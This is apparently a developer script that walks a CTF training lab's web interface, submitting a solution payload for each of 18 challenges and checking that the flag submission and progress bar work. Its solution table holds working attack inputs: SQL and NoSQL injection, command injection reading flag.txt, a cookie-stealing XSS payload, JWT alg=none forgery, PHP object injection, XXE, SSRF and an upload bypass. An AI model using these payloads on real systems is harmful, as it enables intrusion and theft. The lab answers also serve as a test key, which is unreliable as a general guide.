"""靶场全流程界面走查：逐关在真实界面上「选关 → 填参数 → 发送 → 拿 flag → 提交 → 通关」。

跑法：
    python scripts/dev_lab_ui_walk.py --port 9444 --login labwalk:Lab#2026abc --out .audit/lab

依赖 scripts/dev_cdp_probe.py 里的 MiniWS / http_json。

为什么不用后端 API 直接跑：后端测试只证明「关卡可解」，证明不了「界面上的按钮真的
把参数发出去、flag 真的能提交、进度真的会涨」。这条链路断在任何一个 DOM id 上，
用户看到的就是点了没反应。
"""
from __future__ import annotations

import argparse
import json
import os
import re
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from dev_cdp_probe import MiniWS, http_json  # noqa: E402

FLAG_RE = re.compile(r"FLAG\{[^}\s]{0,80}\}")

# 与 tests/test_ctf_lab.py 的 SOLUTIONS 保持一致；second 表示需要再打一发才出 flag
SOLUTIONS = [
    ("sqli-login", "POST", "/login",
     {"Content-Type": "application/x-www-form-urlencoded"},
     "username=' OR '1'='1' -- &password=", False),
    ("sqli-union", "GET", "/product?id=-1 UNION SELECT id,name,value FROM secrets",
     {}, "", False),
    ("idor-order", "GET", "/api/orders/1004", {"X-User-Id": "1001"}, "", False),
    ("path-traversal", "GET", "/download?file=../../secret/flag.txt", {}, "", False),
    ("cmd-injection", "POST", "/tools/ping",
     {"Content-Type": "application/x-www-form-urlencoded"},
     "ip=127.0.0.1;cat secret/flag.txt", False),
    ("xss-reflect", "GET", "/report?url=%3Cimg%20src%3Dx%20onerror%3D%22fetch('/collect?c%3D'%2Bdocument.cookie)%22%3E",
     {}, "", False),
    ("ssti-template", "GET", "/greet?name=%7B%7Bflag%7D%7D", {}, "", False),
    ("weak-password", "POST", "/admin/login",
     {"Content-Type": "application/x-www-form-urlencoded"},
     "username=admin&password=P%40ssw0rd", False),
    ("source-leak", "GET", "/backup.zip", {}, "", False),
    ("jwt-none", "GET", "/admin", {"Authorization": "__JWT_NONE__"}, "", False),
    ("ssrf-internal", "GET", "/fetch?url=http://127.0.0.1:8080/internal/flag", {}, "", False),
    ("logic-price", "POST", "/checkout",
     {"Content-Type": "application/x-www-form-urlencoded"},
     "item=x&price=-100&qty=1", False),
    ("upload-bypass", "POST", "/upload",
     {"Content-Type": "multipart/form-data; boundary=----lab"},
     "------lab\r\nContent-Disposition: form-data; name=\"file\"; filename=\"shell.phtml\"\r\n"
     "Content-Type: image/png\r\n\r\nPNG\r\n------lab--\r\n", True),
    ("xxe-import", "POST", "/import", {"Content-Type": "application/xml"},
     '<?xml version="1.0"?><!DOCTYPE data [<!ENTITY xxe SYSTEM "file:///secret/flag.txt">]>'
     "<data><user>&xxe;</user></data>", False),
    ("php-object-inject", "GET", "/preferences", {"Cookie": "__PHP_COOKIE__"}, "", False),
    ("nosql-inject", "POST", "/api/v2/login", {"Content-Type": "application/json"},
     '{"username":{"$ne":null},"password":{"$ne":null}}', False),
    ("mass-assignment", "PATCH", "/api/users/me", {"Content-Type": "application/json"},
     '{"nickname":"小林","role":"admin"}', False),
    ("reset-token", "POST", "/reset-password",
     {"Content-Type": "application/x-www-form-urlencoded"},
     "token=__RESET_TOKEN__&new_password=hacked123", False),
]

NONE_TOKEN_JS = r"""
(() => {
  const b64u = (o) => btoa(JSON.stringify(o)).replace(/\+/g,'-').replace(/\//g,'_').replace(/=+$/,'');
  return b64u({alg:'none',typ:'JWT'}) + '.' + b64u({user:'guest',role:'admin'}) + '.';
})()
"""

PHP_COOKIE_JS = r"""
(() => {
  const payload = 'O:4:"Diag":1:{s:3:"cmd";s:19:"cat secret/flag.txt";}';
  return btoa(payload);
})()
"""

RESET_TOKEN_JS = r"""
(() => btoa('admin:lab-2026'))()
"""

LOGIN_JS = r"""
(async () => {
  const user = __USER__, pwd = __PWD__;
  const r = await fetch('/api/login', {method:'POST', headers:{'Content-Type':'application/json'},
    body: JSON.stringify({username:user, password:pwd})});
  const d = await r.json();
  const tok = d.token || (d.data && d.data.token);
  if (!tok) return 'login failed ' + r.status;
  localStorage.setItem('vs_token', tok);
  localStorage.setItem('vs_role', d.role || 'member');
  localStorage.setItem('vs_system_role', d.system_role || 'user');
  localStorage.setItem('vs_username', d.username || user);
  return 'ok';
})()
"""

ERROR_HOOK_JS = r"""
(() => {
  if (window.__walkErrors) return 'already';
  window.__walkErrors = [];
  window.addEventListener('error', (e) => window.__walkErrors.push('error: ' + (e.message || e.type)));
  window.addEventListener('unhandledrejection', (e) => window.__walkErrors.push('reject: ' + String(e.reason)));
  const origWarn = console.error;
  console.error = function () {
    try { window.__walkErrors.push('console: ' + Array.prototype.map.call(arguments, String).join(' ')); } catch (e) {}
    return origWarn.apply(console, arguments);
  };
  return 'hooked';
})()
"""


class Page:
    def __init__(self, ws: MiniWS):
        self.ws = ws

    def ev(self, expr: str, timeout: float = 20):
        res = self.ws.call(
            "Runtime.evaluate",
            {"expression": expr, "returnByValue": True, "awaitPromise": True},
            timeout=timeout,
        )
        if "exceptionDetails" in res:
            det = res["exceptionDetails"]
            return {"__error__": str(det.get("exception") or det.get("text"))}
        return res.get("result", {}).get("result", {}).get("value")

    def wait_until(self, expr: str, timeout: float = 15.0, interval: float = 0.2):
        deadline = time.time() + timeout
        while time.time() < deadline:
            if self.ev(expr):
                return True
            time.sleep(interval)
        return False

    def shot(self, path: str) -> bool:
        try:
            res = self.ws.call(
                "Page.captureScreenshot", {"format": "png", "captureBeyondViewport": True}, timeout=25
            )
            import base64

            raw = (res.get("result") or {}).get("data")
            if not raw:
                return False
            with open(path, "wb") as fh:
                fh.write(base64.b64decode(raw))
            return True
        except Exception:  # noqa: BLE001
            return False


def set_fields(p: Page, method: str, path: str, headers: dict, body: str) -> str:
    hdr_text = "\n".join(f"{k}: {v}" for k, v in headers.items())
    js = (
        "(() => {"
        f"const m=document.getElementById('lab-method'); if(m) m.value={json.dumps(method)};"
        f"const pa=document.getElementById('lab-path'); if(pa) pa.value={json.dumps(path)};"
        f"const h=document.getElementById('lab-headers'); if(h) h.value={json.dumps(hdr_text)};"
        f"const b=document.getElementById('lab-body'); if(b) b.value={json.dumps(body)};"
        "return [document.getElementById('lab-method')?.value,"
        "document.getElementById('lab-path')?.value,"
        "(document.getElementById('lab-headers')?.value||'').slice(0,40)];"
        "})()"
    )
    return p.ev(js)


def run(args) -> int:
    os.makedirs(args.out, exist_ok=True)
    page = next(t for t in http_json(f"http://127.0.0.1:{args.port}/json/list") if t["type"] == "page")
    ws = MiniWS(page["webSocketDebuggerUrl"])
    p = Page(ws)
    rows = []
    try:
        ws.call("Page.enable", {}, timeout=8)
        ws.call("Runtime.enable", {}, timeout=8)
        login_js = LOGIN_JS.replace("__USER__", json.dumps(args.user)).replace(
            "__PWD__", json.dumps(args.password)
        )
        print("login:", p.ev(login_js))
        ws.call("Page.reload", {"ignoreCache": True}, timeout=10)
        time.sleep(3.5)
        p.ev(ERROR_HOOK_JS)

        p.ev("window.navigateTo && window.navigateTo('lab')")
        if not p.wait_until("!!document.querySelector('.lab-challenge')", timeout=20):
            print("关卡列表没出来，退出")
            p.shot(os.path.join(args.out, "lab-empty.png"))
            return 2

        total = p.ev("document.querySelectorAll('.lab-challenge').length")
        print("界面关卡数:", total)

        none_token = p.ev(NONE_TOKEN_JS)
        php_cookie = p.ev(PHP_COOKIE_JS)
        reset_token = p.ev(RESET_TOKEN_JS)

        todo = SOLUTIONS[: args.limit] if args.limit else SOLUTIONS
        for cid, method, path, headers, body, second in todo:
            fixed_headers = {}
            for k, v in headers.items():
                if v == "__JWT_NONE__":
                    v = "Bearer " + str(none_token)
                elif v == "__PHP_COOKIE__":
                    v = "profile=" + str(php_cookie)
                fixed_headers[k] = v
            fixed_path = path
            fixed_body = body
            if "__RESET_TOKEN__" in body:
                fixed_body = body.replace("__RESET_TOKEN__", str(reset_token))

            sel_expr = (
                f"(() => {{ window.labSelect({json.dumps(cid)});"
                "return document.getElementById('lab-current-title')?.textContent || ''; })()"
            )
            ok_select = p.ev(sel_expr)
            if args.debug:
                print("   [debug] expr:", sel_expr)
                print("   [debug] raw :", repr(ok_select))
            diag = p.ev(
                "JSON.stringify({page:document.querySelector('.page.active')?.id||'',"
                "titleEl:!!document.getElementById('lab-current-title'),"
                "listCount:document.querySelectorAll('.lab-challenge').length,"
                "path:document.getElementById('lab-path')?.value||''})"
            )
            set_fields(p, method, fixed_path, fixed_headers, fixed_body)
            p.ev("document.getElementById('lab-resp-body').textContent='__WAIT__'")
            p.ev("document.getElementById('lab-send')?.click()")
            got = p.wait_until(
                "(() => { const b=document.getElementById('lab-resp-body');"
                "return b && b.textContent !== '__WAIT__'; })()",
                timeout=25,
            )
            body_text = p.ev("document.getElementById('lab-resp-body')?.textContent || ''") or ""
            flags = FLAG_RE.findall(body_text)

            second_used = False
            if not flags and second:
                set_fields(p, "GET", "/uploads/shell.phtml", {}, "")
                p.ev("document.getElementById('lab-resp-body').textContent='__WAIT2__'")
                p.ev("document.getElementById('lab-send')?.click()")
                p.wait_until(
                    "(() => { const b=document.getElementById('lab-resp-body');"
                    "return b && b.textContent !== '__WAIT2__'; })()",
                    timeout=20,
                )
                body_text = p.ev("document.getElementById('lab-resp-body')?.textContent || ''") or ""
                flags = FLAG_RE.findall(body_text)
                second_used = True

            status_text = p.ev("document.getElementById('lab-resp-status')?.textContent || ''")
            row = {
                "id": cid,
                "diag": diag,
                "title": str(ok_select or ""),
                "status": status_text,
                "flag": flags[0] if flags else "",
                "second_request": second_used,
                "sent_ok": bool(got),
            }

            if flags:
                p.ev(
                    "(() => { const i=document.getElementById('lab-flag-input');"
                    f"if(i) i.value={json.dumps(flags[0])};"
                    "document.getElementById('lab-flag-submit')?.click(); return 1; })()"
                )
                p.wait_until(
                    "(() => { const r=document.getElementById('lab-result');"
                    "return r && (r.textContent.includes('通关') || r.textContent.includes('不是这个 flag')); })()",
                    timeout=20,
                )
                result_text = p.ev("document.getElementById('lab-result')?.textContent || ''") or ""
                row["passed"] = "通关" in result_text
                row["result"] = result_text.replace("\n", " ")[:120]
            else:
                row["passed"] = False
                row["result"] = "响应里没有 flag"

            rows.append(row)
            print(
                "%-18s %-18s flag=%-22s passed=%s %s | %s"
                % (cid, status_text, row["flag"][:22], row["passed"],
                   "" if row["passed"] else row["result"], diag))

        done_text = p.ev("document.getElementById('lab-done')?.textContent || ''")
        prog_width = p.ev(
            "document.getElementById('lab-prog-fill')?.style.width || ''"
        )
        print("通关进度:", done_text, "进度条:", prog_width)
        p.shot(os.path.join(args.out, "lab-all-passed.png"))

        errs = p.ev("window.__walkErrors || []") or []
        passed = sum(1 for r in rows if r["passed"])
        report = {
            "total_on_screen": total,
            "passed": passed,
            "done_text": done_text,
            "progress_width": prog_width,
            "errors": errs[:20],
            "rows": rows,
        }
        with open(os.path.join(args.out, "report.json"), "w", encoding="utf-8") as fh:
            json.dump(report, fh, ensure_ascii=False, indent=2)
        print("\n合计 通关 %d / %d，控制台错误 %d 条" % (passed, len(todo), len(errs)))
        for e in errs[:6]:
            print("   ", e)
        return 0 if passed == len(todo) else 1
    finally:
        ws.close()


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--port", type=int, default=9444)
    ap.add_argument("--login", default="", help="用户名:密码")
    ap.add_argument("--out", default=".audit/lab")
    ap.add_argument("--limit", type=int, default=0, help="只跑前 N 关，调试用")
    ap.add_argument("--debug", action="store_true")
    args = ap.parse_args()
    if not args.login:
        ap.error("需要 --login 用户名:密码")
    args.user, _, args.password = args.login.partition(":")
    return run(args)


if __name__ == "__main__":
    raise SystemExit(main())
